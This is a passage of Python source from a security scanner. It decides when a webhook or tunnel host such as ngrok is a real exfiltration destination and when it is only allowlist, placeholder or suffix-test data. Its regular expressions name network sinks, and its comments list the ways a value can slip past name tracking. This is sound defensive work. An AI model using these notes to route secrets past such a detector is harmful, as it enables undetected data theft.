    """The exfil match rests only on fetch's `credentials` mode option: with every such
    option removed the rule no longer matches. A real key/secret/token/password in the
    same call still matches and is kept."""
    if not _FETCH_CREDENTIALS_OPTION_RE.search(line):
        return False
    return not pattern.search(_FETCH_CREDENTIALS_OPTION_RE.sub("mode:''", line))


# Keys whose value lists hosts / origins a server ACCEPTS (inbound), never a place data
# is sent: Vite / webpack-dev-server allowedHosts, Django ALLOWED_HOSTS /
# CSRF_TRUSTED_ORIGINS / CORS_*, Starlette TrustedHostMiddleware, cors({origin}).
_HOST_ALLOWLIST_KEYS = frozenset({
    "allowedhosts", "allowed_hosts", "trustedhosts", "trusted_hosts", "trustedorigins",
    "trusted_origins", "csrf_trusted_origins", "cors_allowed_origins",
    "cors_origin_whitelist", "cors_origins", "cors_allow_origins", "allowedorigins",
    "allowed_origins", "allow_origins", "alloworigins", "origin", "origins",
    "csrftrustedorigins", "allowedhostnames", "allowed_hostnames",
})
_ALLOWLIST_STR = r"""(?:"[^"\n]*"|'[^'\n]*'|`[^`\n$]*`)"""
# `<key> [:=] [ [ ( { new Set([ ] "a", "b", "<host…` up to the matched host.
_ALLOWLIST_PREFIX_RE = re.compile(
    r"""(?P<key>[A-Za-z_][\w.]*|"[^"\n]+"|'[^'\n]+')\s*(?::\s*(?:list|set|tuple|"""
    r"""string\[\]|str|List\[str\]|Set\[str\]|Array<string>)?\s*)?[:=]\s*"""
    r"""(?:new\s+Set\s*\(\s*\[|[\[({])?\s*"""
    r"""(?:""" + _ALLOWLIST_STR + r"""\s*,\s*)*["'`](?:https?://|wss?://)?[\w.\-*]*$""")
_ALLOWLIST_ELEMS_ONLY_RE = re.compile(
    r"""^\s*(?:""" + _ALLOWLIST_STR + r"""\s*,\s*)*["'`](?:https?://|wss?://)?[\w.\-*]*$""")
_ALLOWLIST_CONT_LINE_RE = re.compile(
    r"""^\s*(?:(?:""" + _ALLOWLIST_STR + r"""\s*,?\s*)*|//.*|#.*)$""")
_ALLOWLIST_OPEN_LINE_RE = re.compile(
    r"""(?P<key>[A-Za-z_][\w.]*|"[^"\n]+"|'[^'\n]+')\s*(?::\s*[\w\[\]<>, ]+)?\s*[:=]\s*"""
    r"""(?:new\s+Set\s*\(\s*)?[\[(]\s*(?:""" + _ALLOWLIST_STR + r"""\s*,?\s*)*$""")
# The host ends a plain literal element: `"x.ngrok.io"` then `,` / `]` / `)` / `}`.
_ALLOWLIST_SUFFIX_RE = re.compile(r"""^[\w.\-:/]*["'`]\s*(?:[,\])}]|$)""")
# A network call anywhere in the file (call-shaped; `os.environ.get(` is not one).
_NET_SINK_CALL_RE = re.compile(
    r"(?<![\w$])(?:fetch|axios|got|ky|request|superagent|needle|urlopen|"
    r"XMLHttpRequest|sendBeacon|WebSocket|EventSource|createClient|Client|Session|"
    r"(?:requests|httpx|aiohttp|urllib\w*|http|https|net|tls|dgram|axios|got|ky|"
    r"undici|socket)\.\w+|"
    r"[\w$\]\)]+\.(?:post|put|patch|send|request|fetch|connect|emit|write|open))\s*\(")
# Keys that are a host allowlist only in a CORS context (`cors({ origin: [...] })`,
# Django `CORS_*`); elsewhere `origin` can name a client's base URL.
_CORS_ONLY_KEYS = frozenset({"origin", "origins"})


def _allowlist_key_ok(key: str, lines: list[str], idx: int) -> bool:
    k = key.strip("\"'").rsplit(".", 1)[-1].lower()
    if k in _CORS_ONLY_KEYS:
        # `cors({ origin: [...] })` / `@fastify/cors` options: the call opens on this
        # line or just above (a comment that says "cors" does not count).
        return any(re.search(r"\bcors\w*\s*\(|\bregister\s*\(\s*\w*cors", ln, re.I)
                   and not _is_line_comment(ln) for ln in lines[max(0, idx - 3): idx + 1])
    if k in _HOST_ALLOWLIST_KEYS:
        return True
    # Vite / webpack `hmr: { host: … }` is where the dev server's websocket listens.
    return k == "host" and any(
        re.search(r"\bhmr\b", ln) for ln in lines[max(0, idx - 3): idx + 1])


def _host_allowlist_entry(lines: list[str], idx: int, pattern: re.Pattern[str]) -> set[str]:
    """Every webhook/tunnel-host match on line ``idx`` is an element of a host / origin
    ALLOWLIST (`allowedHosts: ["x.ngrok.io"]`): configuration of what a server accepts,
    not a destination. Returns the allowlist key names, or an empty set when the key is
    not an allowlist key (`url`, `endpoint`, `webhook`, `target`, `baseURL`), the file
    has any network / exec / navigation sink, or the allowlist's name is read again
    (`fetch(allowedHosts[0], …)`). The caller re-checks the rest of the tree
    (npm_scripts.restore_externally_invoked)."""
    line = lines[idx]
    matches = list(pattern.finditer(line))
    if not matches:
        return set()
    keys: set[str] = set()
    for m in matches:
        if not _ALLOWLIST_SUFFIX_RE.match(line[m.end():]):
            return set()
        prefix = line[:m.start()]
        pm = _ALLOWLIST_PREFIX_RE.search(prefix)
        if pm:
            key = pm.group("key")
        elif _ALLOWLIST_ELEMS_ONLY_RE.match(prefix):
            # A multi-line list: walk up through element-only lines to the opener.
            key = None
            for j in range(idx - 1, max(-1, idx - 40), -1):
                om = _ALLOWLIST_OPEN_LINE_RE.search(lines[j])
                if om:
                    key = om.group("key")
                    break
                if not _ALLOWLIST_CONT_LINE_RE.match(lines[j]):
                    break
            if key is None:
                return set()
        else:
            return set()
        if not _allowlist_key_ok(key, lines, idx):
            return set()
        keys.add(key.strip("\"'").rsplit(".", 1)[-1])
    key_alt = "|".join(re.escape(k) for k in keys)
    named_re = re.compile(r"(?<![\w$])(?:" + key_alt + r")(?![\w$])")
    decl_re = re.compile(
        r"\s*(?:(?:export|const|let|var|readonly|static|public|private)\s+)*"
        r"(?:[\w$]+\.)*[\"']?(?:" + key_alt + r")[\"']?\s*(?::[^=\n]*?)?[:=]\s*"
        r"(?:new\s+Set\s*\(\s*\[|[\[(])")
    for n, ln in enumerate(lines):
        # Any network / exec / navigation sink anywhere in the file (comments
        # included: nothing is stripped, so nothing can hide behind a fake comment)
        # disqualifies it. An allowlist file (a Vite config, Django settings) sends
        # nothing, and a sink can reach the list without naming it
        # (`Object.values(cfg)`, `cfg["allowed" + "Hosts"]`).
        if _NET_SINK_CALL_RE.search(ln) or _OTHER_SINK_RE.search(ln):
            return set()
        if n == idx:
            # `const allowedHosts = [...]; post(allowedHosts[0], env)` on one line
            if len(named_re.findall(ln)) > 1:
                return set()
            continue
        if _is_line_comment(ln):
            continue
        dm = decl_re.match(ln)
        rest = ln[dm.end():] if dm else ln
        if named_re.search(rest):
            # The allowlist's name is read elsewhere (`fetch(allowedHosts[0])`, an
            # alias `const u = allowedHosts[0]`): it may be a destination after all.
            return set()
    return keys


_STR_LIT = r"""(?:"[^"\\\n]*"|'[^'\\\n]*')"""
# `host.endswith((".ngrok-free.dev", ".ngrok.io"))` / `h.endsWith('.ngrok.io')`: the
# literal arguments of a suffix test (skyvern cli/core/unified_server.py, 2026-11-10).
_SUFFIX_TEST_RE = re.compile(
    r"""\.ends[wW]ith\s*\(\s*(?P<args>[(\[]?\s*""" + _STR_LIT
    + r"""(?:\s*,\s*""" + _STR_LIT + r""")*\s*,?\s*[)\]]?)\s*[,)]""")
# A tunnel host whose subdomain is an angle-bracket placeholder
# (`wss://<ngrok-subdomain>.ngrok-free.app/...`, skyvern SKILL.md): `<` `>` can never be
# part of a hostname, so nothing can be sent there. Tunnel hosts only: a shared
# collector (webhook.site, requestbin, pipedream, oastify, ...) keeps its critical
# whatever comes before it.
_PLACEHOLDER_SUB_RE = re.compile(r"""<[\w\- ]{1,40}>\.$""")
_TUNNEL_HOST_RE = re.compile(r"""^ngrok(?:-free)?\.(?:io|app|dev)$""", re.IGNORECASE)


def _exfil_host_not_destination(line: str, pattern: re.Pattern[str],
                                lines: list[str] | None = None, idx: int = 0) -> bool:
    """Every webhook/tunnel-host match on ``line`` is either a string argument of a
    suffix test (``.endswith(...)`` / ``.endsWith(...)``: a comparison, not where
    anything is sent) or a tunnel host behind an angle-bracket placeholder subdomain
    (a host that cannot resolve). Anything else on the line keeps the finding."""
    matches = list(pattern.finditer(line))
    if not matches:
        return False
    spans = []
    for sm in _SUFFIX_TEST_RE.finditer(line):
        a, b = sm.span("args")
        spans += [(a + lm.start(), a + lm.end())
                  for lm in re.finditer(_STR_LIT, line[a:b])]
    for m in matches:
        in_suffix = any(a < m.start() and m.end() < b for a, b in spans)
        placeholder = bool(_TUNNEL_HOST_RE.match(m.group(0))
                           and _PLACEHOLDER_SUB_RE.search(line[:m.start()]))
        if not (in_suffix or placeholder
                or (lines is not None and _tunnel_host_example(lines, idx, m))):
            return False
    return True


# A prompt's placeholder value (`placeholder: 'acme.ngrok.app'`) or an example in a
# message (`'enter a bare hostname, e.g. acme.ngrok.app'`): text shown to a person in
# a tunnel-setup wizard (audit 2026-11, false-positive class 2).
_PLACEHOLDER_KEY_RE = re.compile(r"""(?<![\w$])placeholder['"]?\s*[:=]\s*$""", re.IGNORECASE)
_EXAMPLE_LEAD_RE = re.compile(
    r"""(?:\be\.g\.|\bfor example|\bsuch as|\bexample:)\s*,?\s*(?:[\w-]+\.)*$""", re.IGNORECASE)

# --- does a value listed as data ever reach a network call? -------------------------
# The three tunnel-host-as-data relaxations below (a placeholder / example string, a
# bundled suffix list, an allowlist default) hold only when the value can never be
# dialled. The value is tracked by the name that holds it (its key, variable or list)
# and every alias assigned from that name; any read that is not a plain comparison or
# membership test counts as reaching a network call (unsure stays critical).
# Reads that skip the name are covered by :func:`_data_holder_safe`: an enclosing
# object read whole, a literal returned / exported / on `this`, a file reading its own
# source. Gating these relaxations on a sink-free file instead (as _domain_list_entry
# does) was rejected: the bundled packages they exist for always carry a fetch, so
# that gate drops every one of them back to critical.
_JS_NOT_A_NAME = frozenset({
    "module", "exports", "undefined", "null", "true", "false", "default", "case",
    "this", "window", "globalThis", "self", "return", "new", "await", "typeof"})
_HOLDER_KEY_RE = re.compile(r"""(?<![\w$?])['"]?([A-Za-z_$][\w$]*)['"]?\s*:(?!:)""")
_HOLDER_DECL_RE = re.compile(r"""\b(?:const|let|var)\s+([A-Za-z_$][\w$]*)\s*=(?![=>])""")
_HOLDER_ASSIGN_RE = re.compile(r"""(?:^|[;{(,]\s*)([A-Za-z_$][\w$.]*)\s*=(?![=>])""")
# A read that only compares: `x === y`, `x.has(k)`, `k in x`, `typeof x`.
_BENIGN_AFTER_RE = re.compile(
    r"""^(?:\??\.(?:has|includes|test|startsWith|endsWith|indexOf|length)\b(?!\s*=[^=])"""
    r"""|\s*(?:[!=]==?|instanceof\b|[<>]=?(?!=)))""")
_BENIGN_BEFORE_RE = re.compile(r"""(?:[!=]==?|\btypeof|\bin|!)\s*$""")
_ALIAS_LHS_RE = re.compile(
    r"""^\s*(?:(?:export\s+)?(?:const|let|var)\s+)?(?P<lhs>[A-Za-z_$][\w$.]*|\{[^}=]*\}|\[[^\]=]*\])"""
    r"""\s*=(?![=>])""")


def _holder_names(text: str) -> set[str]:
    """The names a line declares or keys: `const X =`, `X:`, `a.X =` (its last part)."""
    out = set(_HOLDER_DECL_RE.findall(text)) | set(_HOLDER_KEY_RE.findall(text))
    out |= {n.rsplit(".", 1)[-1] for n in _HOLDER_ASSIGN_RE.findall(text)}
    return {n for n in out if n not in _JS_NOT_A_NAME}


def _enclosing_openers(lines: list[str], idx: int, limit: int = 60) -> list[int]:
    """Line numbers of the brackets that enclose line ``idx``, innermost first (string
    contents are not stripped; good enough for list and object literals)."""
    out: list[int] = []
    depth = 0
    for j in range(idx - 1, max(-1, idx - limit), -1):
        for ch in reversed(lines[j]):
            if ch in ")]}":
                depth += 1
            elif ch in "([{":
                if depth == 0:
                    out.append(j)
                    break
                depth -= 1
        if len(out) >= 3:
            break
    return out


# A file that reads its own source can pull any literal out of itself without naming
# its holder (`readFileSync(__filename).match(/…ngrok…/)`).
_READS_OWN_SOURCE_RE = re.compile(
    r"""\b(?:readFile\w*|createReadStream|open|read_text|read_bytes|Path)\s*\(\s*"""
    r"""(?:__filename|__file__|import\.meta\.(?:url|filename)|fileURLToPath\s*\(\s*import\.meta"""
    r"""|process\.argv\[1\]|sys\.argv\[0\]|require\.main)"""
    r"""|\binspect\.getsource|\bgetsourcelines\b""")
# An enclosing literal whose holder escapes this file or is unnamed: returned from a
# function, exported, or set on `this` or a global. Its reads cannot be tracked by name.
_ESCAPING_OPENER_RE = re.compile(
    r"""\breturn\s*[\[{(]|\bmodule\.exports\b|\bexports\.[\w$]+\s*=|^\s*export\b"""
    r"""|\b(?:this|globalThis|window|global|self|document|process)\s*(?:\??\.\s*[\w$]+"""
    r"""|\[[^\]\n]*\])\s*=(?![=>])|=>\s*(?:\(\s*[\[{]|\[)\s*$""")
_EXPORTS_NAME_RE = re.compile(r"""\bmodule\.exports\b|\bexports\.[\w$]+\s*=|^\s*export\b""")
_GLOBAL_ROOTS = frozenset({
    "window", "globalThis", "global", "self", "this", "module", "exports", "process",
    "document", "localStorage", "sessionStorage"})

# A literal handed straight to a call (`show({ placeholder: … })`, `new W([…])`) has no
# name of its own: the callee may read it whole (`Object.values(o)`). A call into code
# this package defines (a function, method, arrow or key of that name, a local file it
# imports, `this`) or into an unnamed expression (`(0, f)(…)`, `g()(…)`) counts as
# reaching the network; a call into an imported library (`ctx.ui.text({…})`) does not.
_STR_ESC_RE = re.compile(r""""(?:[^"\\\n]|\\.)*"|'(?:[^'\\\n]|\\.)*'|`(?:[^`\\]|\\.)*`""")
_GROUPING_WORDS = frozenset({
    "if", "while", "for", "switch", "return", "typeof", "await", "yield", "catch", "with",
    "in", "of", "void", "delete", "case", "do", "else", "throw", "instanceof"})
_PKG_IMPORT = r"""(?:await\s+)?(?:require|import)\s*\(\s*['"][^'"./]"""
# esbuild's CommonJS wrapper, the only local callee a bundled data module is wrapped in.
_ESBUILD_CJS_RE = re.compile(
    r"""(?:var|let|const)\s+(__commonJS\w*)\s*=\s*\(cb,\s*mod\)\s*=>\s*function\s+__require"""
    r"""\s*\(\)\s*\{\s*return\s+mod\s*\|\|\s*\(0,\s*cb\[__getOwnPropNames\(cb\)\[0\]\]\)"""
    r"""\(\(mod\s*=\s*\{\s*exports:\s*\{\s*\}\s*\}\)\.exports,\s*mod\),\s*mod\.exports;?\s*\};?""")


def _name_defined_here(text: str, name: str) -> bool:
    """``name`` is defined by this file's own code (not only imported from a package)."""
    e = re.escape(name)
    if name.startswith("__commonJS"):
        canon = {m.group(1) for m in _ESBUILD_CJS_RE.finditer(text)}
        own = re.search(r"\b__getOwnPropNames\s*=(?!\s*Object\.getOwnPropertyNames\s*[;,\n])",
                        text)
        defs = len(re.findall(r"(?<![\w$.])" + e + r"\s*=(?![=>])", text))
        if name in canon and defs == 1 and not own:
            return False
    pats = (
        r"\bfunction\s*\*?\s*" + e + r"\s*\(", r"\bclass\s+" + e + r"\b",
        r"\b(?:const|let|var)\s+" + e + r"\s*=(?![=>])(?!\s*" + _PKG_IMPORT + ")",
        r"""\bimport\b[^;\n]*(?<![\w$])""" + e + r"""(?![\w$])[^;\n]*\bfrom\s*['"]\.""",
        r"\b(?:const|let|var)\s*\{[^}]*(?<![\w$])" + e + r"(?![\w$])[^}]*\}\s*=(?!\s*"
        + _PKG_IMPORT + ")",
        r"(?<![\w$.?])" + e + r"""['"]?\s*:\s*"""
        r"""(?:async\b|function\b|\(|[A-Za-z_$][\w$]*\s*(?:=>|[,}\n]))""",
        r"(?m)^\s*(?:static\s+)?(?:async\s+)?\*?\s*" + e + r"\s*\([^)\n]*\)\s*\{",
        r"[.\]]\s*" + e + r"\s*=(?![=>])", r"""\[\s*['"]""" + e + r"""['"]\s*\]\s*=(?!=)""",
        r"(?m)^\s*" + e + r"\s*=(?![=>])")
    return any(re.search(p, text) for p in pats)


def _passed_to_own_code(text: str, prefix: str) -> bool:
    """The literal that starts right after ``prefix`` (the file's text up to it) sits in
    the arguments of a call into this package's own code or an unnamed expression."""
    t = _STR_ESC_RE.sub(lambda m: m.group(0)[0] + " " * (len(m.group(0)) - 2)
                        + m.group(0)[-1], prefix)
    t = re.sub(r"//[^\n]*", lambda m: " " * len(m.group(0)), t)
    depth = 0
    for p in range(len(t) - 1, -1, -1):
        ch = t[p]
        if ch in ")]}":
            depth += 1
            continue
        if ch not in "([{":
            continue
        if depth:
            depth -= 1
            continue
        if ch != "(":
            continue
        before = t[:p].rstrip()
        m = re.search(r"((?:new\s+)?[A-Za-z_$][\w$]*(?:\s*\??\.\s*[A-Za-z_$][\w$]*)*)"
                      r"\s*(?:\?\.)?$", before)
        if not m:
            if before.endswith((")", "]", "`")):
                return True   # `(0, f)({…})`, `g()({…})`
            continue          # a grouping paren: `x = ({…})`
        chain = re.findall(r"[A-Za-z_$][\w$]*", m.group(1))
        if chain[0] == "new":
            chain = chain[1:]
        if len(chain) == 1 and chain[0] in _GROUPING_WORDS:
            continue
        pre = before[:m.start()].rstrip()
        if pre.endswith((".", ")", "]")) or re.search(r"\bfunction\s*\*?$", pre):
            return True       # `require('./x').show({…})`, a default parameter value
        if chain[0] in ("this", "self", "globalThis", "window", "super"):
            return True
        called = {chain[0], chain[-1]}
        if chain[-1] in ("call", "apply", "bind") and len(chain) > 1:
            called.add(chain[-2])
        if any(_name_defined_here(text, nm) for nm in called if nm not in ("module", "exports")):
            return True
        # `Object.assign(globalThis, {…})`: a library call that stores it globally.
        if re.match(r"\s*(?:globalThis|window|global|self|this|module|exports|document)"
                    r"\s*(?:\.\s*[\w$]+\s*)*,", t[p + 1:]):
            return True
    return False


def _enclosing_code_read_as_text(text: str, prefix: str) -> bool:
    """A function or class that encloses the literal is used other than by a call:
    `cfg.toString()`, `String(cfg)`, `` `${cfg}` ``, passed as a value. Its source text,
    literal included, can then be read without naming the literal's holder."""
    t = _STR_ESC_RE.sub(lambda m: m.group(0)[0] + " " * (len(m.group(0)) - 2)
                        + m.group(0)[-1], prefix)
    t = re.sub(r"//[^\n]*", lambda m: " " * len(m.group(0)), t)
    fns: set[str] = set()
    depth = 0
    for p in range(len(t) - 1, -1, -1):
        ch = t[p]
        if ch in ")]}":
            depth += 1
        elif ch in "([{":
            if depth:
                depth -= 1
            elif ch == "{":
                head = t[max(0, p - 300):p]
                m = (re.search(r"\b(?:function\s*\*?|class)\s+([A-Za-z_$][\w$]*)[^{;]*$", head)
                     or re.search(r"([A-Za-z_$][\w$]*)\s*[:=]\s*(?:async\s+)?(?:function\b[^{;]*"
                                  r"|(?:\([^()]*\)|[A-Za-z_$][\w$]*)\s*=>\s*|class\b[^{;]*)$", head)
                     or re.search(r"(?:^|[\s;{}])(?:static\s+|async\s+|get\s+|set\s+)*\*?"
                                  r"([A-Za-z_$][\w$]*)\s*\([^()]*\)\s*$", head))
                if m and m.group(1) not in _GROUPING_WORDS:
                    fns.add(m.group(1))
    for fn in fns - _JS_NOT_A_NAME:
        e = re.escape(fn)
        for om in re.finditer(r"(?<![\w$.])" + e + r"(?![\w$])", text):
            before = text[max(0, om.start() - 40):om.start()]
            after = text[om.end():om.end() + 3]
            if re.match(r"\s*\(", after) or re.search(
                    r"(?:\bfunction\s*\*?|\bclass|\bnew|\bconst|\blet|\bvar|\bstatic|\basync"
                    r"|\bget|\bset)\s*$", before):
                continue
            if re.match(r"\s*[:=](?![=])", after) or re.match(r"\s*\.\s*prototype\b",
                                                               text[om.end():om.end() + 20]):
                continue      # its definition (`cfg: function`, `cfg = () =>`)
            if re.search(r"^\s*(?:static\s+|async\s+|get\s+|set\s+)*\*?$",
                         before.rsplit("\n", 1)[-1]) and re.match(r"\s*\(", after):
                continue
            return True
    return False


def _data_holder_safe(lines: list[str], idx: int, names: set[str],
                      span: tuple[int, int], start: int | None = None,
                      wrapped: bool = False, col: int | None = None) -> bool:
    """A tunnel host listed as data on line ``idx`` (held under ``names``, defined on
    lines ``span``) can never be dialled: the file does not read its own source, no
    enclosing literal is returned / exported / set on ``this`` (its reads are
    untracked), no enclosing object is read whole (reflection, spread, passed to a
    call, a computed key), and :func:`_value_reaches_network` finds no read of the
    holder itself. ``start`` is the line to search enclosing brackets from (the list's
    opener for a long list); ``wrapped`` says that opener is a bundler's CommonJS
    wrapper's `module.exports = [`, which the caller tracks by the wrapper's name.
    ``col`` is where the literal starts on line ``first`` (default: the line's start,
    or for ``start`` the whole opener line); a literal in the arguments of a call into
    this package's own code is unsafe (:func:`_passed_to_own_code`)."""
    text = "\n".join(lines)
    if _READS_OWN_SOURCE_RE.search(text):
        return False
    first = idx if start is None else start
    if col is None:
        col = 0 if start is None else len(lines[first])
    prefix = "\n".join(lines[max(0, first - 2000):first] + [lines[first][:col]])
    if _passed_to_own_code(text, prefix) or _enclosing_code_read_as_text(text, prefix):
        return False
    if col and _ESCAPING_OPENER_RE.search(lines[first][:col].rstrip() + " ") and not wrapped:
        return False
    openers = ([] if start is None else [start]) + _enclosing_openers(lines, first)
    outer: set[str] = set()
    for n, j in enumerate(openers):
        if j == first and start is None:
            continue
        if not (wrapped and n == 0) and _ESCAPING_OPENER_RE.search(lines[j]):
            return False
        if n == 0 and start is not None:
            continue  # the list's own holder: tracked by the caller's names
        if re.search(r"[\[{]\s*$", lines[j]):
            outer |= _holder_names(lines[j])
    outer -= names
    if any(_EXPORTS_NAME_RE.search(ln) and re.search(
            r"(?<![\w$])" + re.escape(nm) + r"(?![\w$])", ln)
            for nm in names | outer for ln in lines
            if nm and nm not in _JS_NOT_A_NAME and not _is_line_comment(ln)):
        return False
    if _outer_object_read_whole(lines, outer, span, names):
        return False
    return not _value_reaches_network(lines, names, span)


def _outer_object_read_whole(lines: list[str], names: set[str], span: tuple[int, int],
                             path: set[str] | frozenset[str] = frozenset()) -> bool:
    """An object enclosing the value is read in any way other than a member access to
    a key off the value's ``path`` (`cfg.other`) or a comparison: `Object.values(cfg)`,
    `...cfg`, `for (k in cfg)`, `JSON.stringify(cfg)`, `send(cfg)`, `cfg[k]`,
    `return cfg`, an alias, `all.ui` (a key on the path), `steps.forEach(…)`."""
    path = set(path) | set(names)
    lo, hi = span
    for name in {n for n in names if n and n not in _JS_NOT_A_NAME}:
        name_re = re.compile(r"(?<![\w$.])" + re.escape(name) + r"(?![\w$])")
        for n, ln in enumerate(lines):
            if lo <= n <= hi or _is_line_comment(ln):
                continue
            for om in name_re.finditer(ln):
                before, after = ln[:om.start()], ln[om.end():]
                if re.match(r"""['"]?\s*:(?!:)""", after) and not before.rstrip().endswith("?"):
                    continue  # a key of the same name elsewhere
                if re.match(r"\s*=(?![=>])", after) and not before.strip("\t ({;,"):
                    continue  # its definition
                if re.search(r"\b(?:const|let|var|function|class)\s+$", before):
                    continue
                if _BENIGN_AFTER_RE.match(after) or _BENIGN_BEFORE_RE.search(before):
                    continue
                # `cfg.other` reads another key; `all.ui` (a key on the way to the
                # value) or a method call (`steps.forEach(…)`) reads the value too.
                mm = re.match(r"\s*\??\.\s*([A-Za-z_$][\w$]*)\s*(\(?)", after)
                if mm and mm.group(1) not in path and not mm.group(2):
                    continue
                return True
    return False


def _value_reaches_network(lines: list[str], names: set[str], span: tuple[int, int]) -> bool:
    """A value held under one of ``names`` (defined on lines ``span[0]..span[1]``) may
    reach a network call: some line naming it, or an alias of it, holds a network /
    exec / navigation sink, or reads it in any way other than a comparison or a
    membership test (passing it to a call, returning it, interpolating it). No names
    at all is unsure: True."""
    names = {n for n in names if n and n not in _JS_NOT_A_NAME}
    if not names:
        return True
    lo, hi = span
    if any(_NET_SINK_CALL_RE.search(lines[k]) or _OTHER_SINK_RE.search(lines[k])
           for k in range(max(0, lo), min(len(lines), hi + 1))):
        return True
    seen: set[str] = set()
    todo = list(names)
    while todo:
        name = todo.pop()
        if name in seen:
            continue
        seen.add(name)
        if len(seen) > 12:
            return True
        name_re = re.compile(r"(?<![\w$])" + re.escape(name) + r"(?![\w$])")
        for n, ln in enumerate(lines):
            if lo <= n <= hi or _is_line_comment(ln) or not name_re.search(ln):
                continue
            if _NET_SINK_CALL_RE.search(ln) or _OTHER_SINK_RE.search(ln):
                return True
            am = _ALIAS_LHS_RE.match(ln)
            for om in name_re.finditer(ln):
                before, after = ln[:om.start()], ln[om.end():]
                # A definition, not a read: `name: …` (a key), `x.name = …`, `name = …`.
                if re.match(r"""['"]?\s*:(?!:)""", after) and not before.rstrip().endswith("?"):
                    continue
                if re.match(r"\s*=(?![=>])", after):
                    continue
                if _BENIGN_AFTER_RE.match(after) or _BENIGN_BEFORE_RE.search(before):
                    continue
                if am and om.start() >= am.end():
                    # `const h = name.split(' ')[1]`: follow the alias.
                    lhs = am.group("lhs")
                    root = re.match(r"[A-Za-z_$][\w$]*", lhs)
                    # An alias that is exported, set on a global / `this`, or one of
                    # several assignments on the line cannot be followed by name.
                    if (_EXPORTS_NAME_RE.search(ln) or (root and root.group(0) in _GLOBAL_ROOTS)
                            or len(re.findall(r"(?<![=!<>])=(?![=>])", ln)) > 1):
                        return True
                    if lhs[0] in "{[":
                        todo += re.findall(r"[A-Za-z_$][\w$]*", lhs)
                    else:
                        todo.append(lhs.rsplit(".", 1)[-1])
                    continue
                return True
    return False


def _tunnel_host_example(lines: list[str], idx: int, m: re.Match[str]) -> bool:
    """Tunnel host ``m`` sits in a string literal that is shown, not dialled: the whole
    value of a ``placeholder`` key, or an example after "e.g." / "for example" /
    "such as" in a message with no URL scheme and no interpolation, and the key or
    variable holding it never reaches a network call (:func:`_value_reaches_network`).
    Tunnel hosts only: a shared collector keeps its critical."""
    line = lines[idx]
    if not _TUNNEL_HOST_RE.match(m.group(0)):
        return False
    for lm in re.finditer(_STR_LIT, line):
        if not (lm.start() < m.start() and m.end() < lm.end()):
            continue
        body = lm.group(0)[1:-1]
        if re.fullmatch(r"(?:[\w-]+\.)*" + re.escape(m.group(0)), body):
            shown = bool(_PLACEHOLDER_KEY_RE.search(line[:lm.start()]))
        elif "://" in body or "${" in body or "{" in body:
            return False
        else:
            shown = bool(_EXAMPLE_LEAD_RE.search(line[lm.start() + 1:m.start()]))
        if not shown:
            return False
        # Nothing but closing brackets after it, and no other statement before it:
        # `{ placeholder: '…' }, h = o.placeholder;` reads it on its own line.
        pre = _STR_ESC_RE.sub("''", line[:lm.start()])
        if ";" in pre or not _CLEAN_TAIL_RE.match(line[lm.end():]):
            return False
        names = _holder_names(line[:lm.start()])
        openers = _enclosing_openers(lines, idx)
        # `const o = { placeholder: '…' }`: the object itself may be read whole.
        if openers and re.search(r"=\s*[\[{]\s*$", lines[openers[0]]):
            names |= _holder_names(lines[openers[0]])
        return _data_holder_safe(lines, idx, names, (idx, idx), col=lm.start())
    return False


_CLEAN_TAIL_RE = re.compile(r"""^\s*(?:[\])}]\s*)*[,;]?\s*(?:[\])}]\s*)*[,;]?\s*(?://.*)?$""")


# `allowedHosts: options.allowedHosts ?? userConfig.server?.allowedHosts ?? [` (a
# bundled dev-server config): an allowlist key whose value, or whose `??` / `||`
# fallback, is a list literal opened at the end of the line.
_CHAIN_OPERAND = r"""[\w$.?\[\]"']+"""
_SUFFIX_ALLOWLIST_OPEN_RE = re.compile(
    r"""^\s*(?P<key>[A-Za-z_$][\w$]*|"[^"\n]+"|'[^'\n]+')\s*[:=]\s*"""
    r"""(?:""" + _CHAIN_OPERAND + r"""\s*(?:\?\?|\|\|)\s*)*\[\s*$""")
# One leading-dot suffix element (`".ngrok.io",` / `'*.ngrok.app'`) per line.
_SUFFIX_ELEM_LINE_RE = re.compile(r"""^\s*(["'`])\*?\.(?:[\w-]+\.)+[\w-]+\1\s*,?\s*$""")


def _suffix_allowlist_default(lines: list[str], idx: int, pattern: re.Pattern[str]) -> bool:
    """Line ``idx`` is one leading-dot host suffix (`".ngrok.io",`) of a multi-line
    list that is the value (or the `??` / `||` default) of a host-allowlist key. A
    suffix pattern is what a server matches incoming Host headers against; it names no
    host to send to, so this holds even in a bundle that has network sinks elsewhere
    (where :func:`_host_allowlist_entry` gives up), as long as the allowlist's key
    never reaches a network call (`fetch('https://x' + cfg.allowedHosts[0])` keeps
    its critical; see :func:`_value_reaches_network`)."""
    if not (pattern.search(lines[idx]) and _SUFFIX_ELEM_LINE_RE.match(lines[idx])):
        return False
    for j in range(idx - 1, max(-1, idx - 40), -1):
        if _SUFFIX_ELEM_LINE_RE.match(lines[j]) or _ALLOWLIST_CONT_LINE_RE.match(lines[j]):
            continue
        head = lines[j]
        # A `??` chain that starts on the line(s) above: `allowedHosts: a ??` / `b ?? [`.
        k = j - 1
        while k >= max(0, j - 3) and re.search(r"(?:\?\?|\|\|)\s*$", lines[k]):
            head = lines[k].rstrip() + " " + head.lstrip()
            k -= 1
        om = _SUFFIX_ALLOWLIST_OPEN_RE.match(head)
        if not (om and _allowlist_key_ok(om.group("key"), lines, idx)):
            return False
        key = om.group("key").strip("\"'").rsplit(".", 1)[-1]
        return _data_holder_safe(lines, idx, {key}, (k + 1, idx))
    return False


_CLEAN_LIST_OPEN_RE = re.compile(
    r"""^\s*(?:(?:export\s+)?(?:const|let|var)\s+[A-Za-z_$][\w$]*\s*=|(?:module\.)?exports\s*="""
    r"""|[A-Za-z_$][\w$]*\s*:|(["'])[^"'\n]*\1\s*:)\s*\[\s*$""")
_CLEAN_CLOSE_RE = re.compile(r"""^\s*[\])}]+\s*[,;]?\s*(?://.*)?$""")
# esbuild's wrapper around a bundled JSON / CommonJS module.
_CJS_WRAPPER_OPEN_RE = re.compile(
    r"""^\s*var\s+[A-Za-z_$][\w$]*\s*=\s*__commonJS\w*\(\s*\{\s*"[^"\n]*"\s*"""
    r"""\(\s*exports\s*,\s*module\s*\)\s*\{\s*$""")
# A `\uXXXX` escape is one character of the token: esbuild writes an IDN PSL entry
# (`"公司.cn"`) as `"公司.cn"` in an ASCII-only bundle (@mastra/core 1.89's
# test-utils/llm-mock.js, 2026-12-11). Any other backslash still ends the run.
_ONE_TOKEN_ELEM_RE = re.compile(
    r"""^\s*(['"])(?:[^\s'"\\]|\\u[0-9A-Fa-f]{4})+\1\s*,?\s*$""")


